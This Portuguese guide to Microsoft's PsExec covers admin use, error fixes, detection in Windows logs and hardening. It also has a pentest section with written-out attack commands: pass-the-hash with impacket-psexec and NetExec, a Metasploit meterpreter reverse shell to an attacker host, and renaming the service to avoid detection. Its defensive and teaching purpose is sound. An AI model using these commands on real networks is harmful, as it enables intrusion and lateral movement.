---
title: "PsExec: download, comandos, erros comuns e uso no pentest"
description: "O PsExec explicado: download oficial, comandos remotos, PowerShell, SYSTEM e Access is denied. Depois, pass the hash com Impacket, rastros nos logs e defesas."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**O PsExec é a ferramenta da Microsoft que executa um comando em outro computador Windows pela rede.** Aqui você encontra o download oficial, os comandos prontos e a solução para os erros mais comuns. Depois, o lado ofensivo: como usá-lo no movimento lateral, também a partir do Kali e só com o hash, que rastros deixa e como bloqueá-lo.

## O que é o PsExec e para que serve

O PsExec faz parte do **PsTools**, a coleção gratuita de ferramentas Sysinternals, que são da Microsoft. Você informa o nome de um computador e um comando: ele executa lá e devolve o resultado. Não precisa instalar nada antes naquele computador.

Um administrador usa para rodar uma verificação em muitas máquinas ou consertar um PC remoto. Quem ataca usa pelo mesmo motivo: com uma senha válida, passa de um computador para o seguinte. A MITRE o cataloga como S0029 e o liga a grupos como Volt Typhoon, Turla e Akira.

## PsExec download e instalação

Baixe somente na [página oficial da Microsoft](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Um `psexec.exe` obtido em outro lugar pode ter sido adulterado. Pelo PowerShell:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Verifica a assinatura da Microsoft
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

Não há programa de instalação: copie para uma pasta do `PATH` e execute. No ZIP você encontra `PsExec.exe` e `PsExec64.exe`, este para sistemas de 64 bits. Na primeira vez, aceite a licença, senão um script fica parado esperando a janela:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Funciona a partir do Windows 8.1 e do Windows Server 2012. Se o antivírus o marcar como “remote admin”, não quer dizer que esteja infectado: a Microsoft explica que as ferramentas são limpas, mas já foram usadas por vírus.

## Como o PsExec funciona

O PsExec usa peças que o Windows já tem: o compartilhamento de arquivos (**SMB**, porta 445) e os serviços, ou seja, os programas que rodam em segundo plano.

![O que o PsExec faz quando você executa um comando](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtTZXUgUEMgfCBDb21wdXRhZG9yIHJlbW90byZxdW90OywgJnF1b3Q7ISAxICZndDsgMiB8IEVudHJhIG5vIGNvbXBhcnRpbGhhbWVudG8gYWRtaW5pc3RyYXRpdm8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29waWEgbyBhcnF1aXZvIFBTRVhFU1ZDLmV4ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBDcmlhIGUgaW5pY2lhIG8gc2VydmnDp28gUFNFWEVTVkMmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgRGV2b2x2ZSBvIHJlc3VsdGFkbyBkbyBjb21hbmRvJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxNiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjEzMi4yMTciIHk9Ijg5IiB3aWR0aD0iMjk1LjU2NiIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gRW50cmEgbm8gY29tcGFydGlsaGFtZW50bzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjEzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+YWRtaW5pc3RyYXRpdm88L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjE2MSIgeDI9IjQxMCIgeTI9IjE2MSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMTA2Ljk4NiIgeT0iMTg1IiB3aWR0aD0iMzQ2LjAyNyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjIwNyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQ29waWEgbyBhcnF1aXZvIFBTRVhFU1ZDLmV4ZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjM0IiB4Mj0iNDEwIiB5Mj0iMjM0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI5NS40MzA0IiB5PSIyNTgiIHdpZHRoPSIzNjkuMTM5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBDcmlhIGUgaW5pY2lhIG8gc2VydmnDp28gUFNFWEVTVkM8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjMwNyIgeDI9IjQxMCIgeTI9IjMwNyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTA4LjE0MiIgeT0iMzMxIiB3aWR0aD0iMzQzLjcxNiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjM1MyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gRGV2b2x2ZSBvIHJlc3VsdGFkbyBkbyBjb21hbmRvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzODAiIHgyPSIxNTAiIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TZXUgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Db21wdXRhZG9yIHJlbW90bzwvdGV4dD4KPC9zdmc+Cg==)

O resultado volta por um **named pipe**, um canal com nome que dois programas usam para conversar. No fim, o serviço é removido. Não há um botão para ativar o PsExec: no computador remoto precisam existir três coisas.

- **A porta 445 aberta** até o computador remoto.
- **Uma conta de administrador** nesse computador. Ser Domain Admin não é necessário.
- **O compartilhamento `ADMIN$`** acessível e com permissão de gravação: é a pasta `C:\Windows` vista pela rede, que o Windows cria sozinho.

Para verificar tudo de uma vez, tente conectar ao compartilhamento. O asterisco faz aparecer o pedido de senha, que assim não fica gravada:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

Os detalhes do protocolo estão no guia sobre SMB e a porta 445.

## Comandos PsExec: sintaxe e exemplos

Primeiro o computador, depois as opções, por último o comando a executar:

```cmd
psexec \\computer [options] command [arguments]
```

| Opção | O que faz |
| --- | --- |
| `-u` e `-p` | Usuário e senha. Sem `-p` a senha é pedida e não aparece na tela |
| `-s` | Executa como SYSTEM, a conta mais poderosa da máquina |
| `-h` | Usa os direitos completos de administrador, se a conta os tiver |
| `-i` | Mostra o programa na área de trabalho da sessão indicada |
| `-c` | Copia antes o seu programa para o computador remoto |
| `-d` | Não espera o programa terminar |
| `-l` | Executa com os direitos de um usuário limitado |
| `-w` | Pasta de trabalho no computador remoto |
| `-n` | Segundos de espera pela conexão |
| `-r` | Muda o nome do serviço |
| `-accepteula`, `-nobanner` | Sem janela da licença, sem cabeçalho |

Evite `-p` quando puder. Na rede a senha viaja cifrada, mas no seu PC ela fica na linha de comando, que os logs do Windows podem registrar.

### Abrir um prompt de comando remoto

É o uso mais comum: uma janela `cmd` que trabalha no outro computador.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Digite `hostname` para ter certeza de onde você está, e `exit` para sair. Se basta um comando, coloque no fim:

```cmd
:: Configuração de rede
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Quem está conectado
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Com um pipe é preciso cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Sem `-u` o comando roda com a sua conta, mas de lá não alcança outros recursos da rede. Se ele precisa ler uma pasta compartilhada, indique o usuário com `-u`.

### PsExec como SYSTEM ou como administrador

Com `-s` o comando roda como **SYSTEM**. Serve para o que nem um administrador consegue tocar, por exemplo as chaves de registro SAM e SECURITY. Funciona também no seu PC, se você não indicar um computador:

```cmd
:: Prompt como SYSTEM no computador remoto
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registro do sistema como SYSTEM no seu PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Para os direitos completos da sua conta, sem virar SYSTEM, use `-h`. No segundo exemplo, abra o prompt com “Executar como administrador”.

### PsExec com PowerShell

O PowerShell é um programa como outro qualquer: você o coloca no lugar de `cmd.exe`. Para um script, copie-o antes para o computador remoto e indique o caminho completo, porque `-c` copia só programas executáveis:

```cmd
:: Um comando só
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Um script
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Executar programas, batch e MSI

```cmd
:: Copia um programa do seu PC e o executa
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Um arquivo batch que já está lá
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Um pacote MSI, sem janelas e sem reinício
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

Os caminhos depois do comando são sempre os do computador remoto.

### Vários computadores de uma vez

Escreva um nome por linha em um arquivo de texto e passe-o com a arroba:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Com `\\*` o comando roda em todos os computadores do domínio. Teste antes em apenas um: um erro ali vira erro em todos.

### Ativar serviços e reiniciar um PC à distância

São os trabalhos para os quais um administrador abre o PsExec com mais frequência, geralmente quando os outros acessos ainda estão desligados:

```cmd
:: Ativa o PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Ativa a Área de trabalho remota
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Atualiza as políticas de grupo
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Reinicia daqui a um minuto: aqui o PsExec não é necessário
shutdown /r /m \\192.168.10.50 /t 60
```

Para a Área de Trabalho Remota, a regra dela no firewall também precisa estar aberta. Quem ataca usa os mesmos comandos para abrir um segundo caminho: se você os encontrar nos logs, pergunte quem os executou.

## PsExec: acesso negado (Access is denied) e outros erros

**Access is denied** (acesso negado) tem três causas frequentes:

1. **A conta não é administradora** naquele computador. Verifique com `net use`, como acima.
2. **É uma conta local e o Windows tira os direitos dela pela rede.** É uma proteção do UAC: vale para contas locais, não para as de domínio. A solução limpa é uma conta de domínio que seja administradora daquele PC.
3. **O antivírus bloqueia** a cópia do arquivo ou a criação do serviço. Veja os avisos dele no computador remoto.

Para saber se a proteção do UAC está ativa, no computador remoto:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Se o valor não existir ou for 0, a proteção está ativa. Com 1 ela está desligada: serve para laboratório, não para empresa, porque reabre o caminho para contas locais roubadas.

| Mensagem | O que verificar |
| --- | --- |
| PsExec não é reconhecido como comando | O prompt não encontra o arquivo: entre na pasta em que você o extraiu, ou copie-o para `C:\Windows\System32` |
| `The network path was not found` | Computador desligado, nome errado ou porta 445 fechada. Tente com o endereço IP |
| `Couldn't install PSEXESVC service` | Permissões, antivírus ou compartilhamento `ADMIN$` desativado |
| `The specified service already exists` | Sobrou o serviço da tentativa anterior: remova-o com `sc delete PSEXESVC` |
| `The handle is invalid` | Tente de novo com `-h` ou com `-i` |

## PsExec no pentest: movimento lateral

O movimento lateral é passar de um computador invadido para os outros. Com uma senha ou um hash de administrador, o PsExec dá um shell SYSTEM em poucos segundos. Os comandos a seguir são para laboratórios, CTF e testes autorizados por escrito.

As credenciais costumam vir de um dump de credenciais, do Kerberoasting ou de uma senha reutilizada. Antes de executá-lo em todo lugar, pergunte ao BloodHound qual máquina aproxima você do alvo: cada tentativa deixa rastros.

### impacket-psexec no Kali

No Linux usa-se o `psexec.py` do Impacket, que no Kali se chama `impacket-psexec`. Faz a mesma coisa com um serviço diferente e, no lugar da senha, aceita também o hash ou um ticket:

```bash
# A senha é pedida
impacket-psexec CORP/administrator@192.168.10.50

# Com o hash NT (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Com um ticket Kerberos que você já tem
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Um comando só, sem abrir o shell
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

O pass the hash funciona porque o Windows, com a autenticação NTLM, usa o hash e não a senha. Com o Kerberos ele usa o nome do computador, nunca o IP. Dentro do shell, `lget` baixa um arquivo e `lput` envia um. Se as letras acentuadas saírem erradas, acrescente `-codec ibm850`.

### Descobrir onde as credenciais funcionam

O NetExec testa uma conta em toda a rede. Onde aparece `Pwn3d!` você é administrador, então o PsExec vai funcionar:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Executa um comando
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Antes, verifique a política de bloqueio de conta. Um hash errado testado várias vezes pode bloquear um usuário de verdade.

### PsExec com Metasploit

O módulo do Metasploit faz o mesmo trabalho e deixa uma sessão Meterpreter. Em `SMBPass` você pode colocar a senha ou o par de hashes:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Ele carrega um programa no alvo, e por isso um antivírus o bloqueia com mais facilidade.

### Fazer a mesma coisa sem PsExec

O PsExec automatiza algo que o Windows já sabe fazer com `sc.exe`. Se você não pode levar ferramentas, crie você mesmo o serviço:

```cmd
:: Cria o serviço, o inicia e lê o resultado
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Limpa
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

A inicialização termina com um erro de tempo esgotado, porque `cmd.exe` não é um serviço de verdade. O comando, porém, já foi executado. Se a máquina tem saída para a Internet, dá para executar o PsExec sem baixá-lo:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Mudar o nome do serviço: o que continua visível

Em um teste combinado, você pode verificar se quem defende procura só o nome `PSEXESVC`:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

O nome muda, o resto não. O Windows registra do mesmo jeito um serviço novo. No código do Impacket 0.13.1 continuam iguais também os nomes dos pipes: o principal se chama `RemCom_communicaton`, com um erro de digitação que nenhum programa normal tem.

## Alternativas ao PsExec

| Ferramenta | Porta | Copia um arquivo | Cria um serviço | Quando escolher |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Sim | Sim | Você está no Windows e precisa de SYSTEM logo |
| impacket-psexec | 445 | Sim | Sim | Você está no Linux, ou só tem o hash |
| smbexec | 445 | Não | Sim, a cada comando | O programa carregado é bloqueado |
| wmiexec | 135 e 445 | Não | Não | Você quer evitar o serviço |
| dcomexec | 135 e 445 | Não | Não | O WMI está bloqueado |
| Evil-WinRM | 5985 | Não | Não | O WinRM está ativo e você quer PowerShell |

Para administrar seus computadores no dia a dia, a melhor escolha é o PowerShell Remoting: nada de arquivos copiados e nenhum serviço criado. O PsExec continua útil quando o WinRM está desligado ou quando você precisa de SYSTEM.

## PSEXESVC.exe: reconhecer o PsExec nos logs

`PSEXESVC.exe` é a parte do PsExec que roda no computador remoto, em `C:\Windows`. Se você a encontrar e nenhum administrador usar o PsExec, trate como uma invasão até ter uma explicação.

| Evento | Log | O que informa |
| --- | --- | --- |
| 7045 | System | Foi instalado um serviço: nome, arquivo e conta |
| 4697 | Security | A mesma coisa, se a auditoria “Security System Extension” estiver ativada |
| 4624 tipo 3 | Security | Acesso pela rede: quem e de onde |
| 4672 | Security | O acesso tinha direitos de administrador |
| 5145 | Security | Arquivo aberto ou gravado em `ADMIN$` |
| Sysmon 11 | Sysmon | Arquivo criado em `C:\Windows` |
| Sysmon 17 e 18 | Sysmon | Pipe criado ou usado |

Comece pelo 7045, que não exige configuração. Procure todos os serviços novos, não só os que têm o nome famoso:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Depois junte os sinais: um acesso do tipo 3, um arquivo novo em `C:\Windows` e um serviço novo no mesmo minuto são PsExec ou algo parecido, com qualquer nome. O que significa tipo 3 está no guia sobre os tipos de logon.

### Os rastros que costumam passar despercebidos

Abrimos o programa oficial para ver o que ele grava, sem executá-lo. Além do serviço, ele usa um arquivo de chave:

- **`PSEXEC-<HOST>-<8 digits>.key`** em `C:\Windows`. O nome sempre segue esse padrão, então é um bom indício mesmo se o serviço tiver outro nome.
- **`\pipe\PSEXESVC`**, o pipe do PsExec. Para o Impacket procure `RemCom_`.
- **`EulaAccepted`** no registro do computador de onde partiu o ataque: indica que alguém ali usou o PsExec.

```powershell
# No computador atacado
Get-ChildItem C:\Windows\PSEXEC-*.key

# No computador de origem, com o usuário suspeito
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Remover um serviço que ficou

Se a conexão cair, o serviço pode permanecer. Se você suspeita de um ataque, primeiro salve arquivos e logs, depois:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Como se defender do PsExec

O PsExec não explora uma falha: usa credenciais válidas. Remover o programa adianta pouco; o que importa é tornar inúteis as senhas roubadas. Em ordem de importância:

1. **Senhas diferentes para cada administrador local**, com o [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), que as troca sozinho. Assim, um hash roubado vale para um único PC.
2. **Porta 445 fechada entre os PCs dos usuários.** Quase nunca duas estações precisam conversar, e o firewall do Windows basta.
3. **`LocalAccountTokenFilterPolicy` em 0** ou ausente, como vem por padrão no Windows.
4. **A regra do Defender** que bloqueia processos criados pelo PsExec e pelo WMI. Ative-a primeiro no modo de auditoria.
5. **Administradores do domínio apenas nos servidores que precisam**, nunca nos PCs comuns.

A regra do Defender se ativa assim, no PowerShell como administrador:

```powershell
# Primeiro só registra, para ver o que seria bloqueado
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Quando não aparecerem mais usos legítimos, passe de `AuditMode` para `Enabled`. Não use se você gerencia os PCs com o Microsoft Configuration Manager: o cliente dele depende do WMI.

## Perguntas frequentes sobre o PsExec

### O PsExec é vírus ou é seguro?

É uma ferramenta assinada pela Microsoft, então é segura se você a baixar do site oficial. Os antivírus a sinalizam porque muitos atacantes a usam.

### Como uso o PsExec com outro usuário?

Com `-u DOMAIN\user`. A senha será pedida. Para os direitos completos de administrador, acrescente `-h`.

### O PsExec funciona com o hash no lugar da senha?

A versão da Sysinternals não tem uma opção para hash. `impacket-psexec` tem, com `-hashes`.

### O PsExec vem incluído no Windows 11?

Não, precisa ser baixado à parte. Depois se usa como nas versões anteriores.

### O PsExec deixa rastros?

Sim: pelo menos o evento 7045 e o acesso pela rede. Trocar o nome do serviço não os apaga.

## Fontes

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
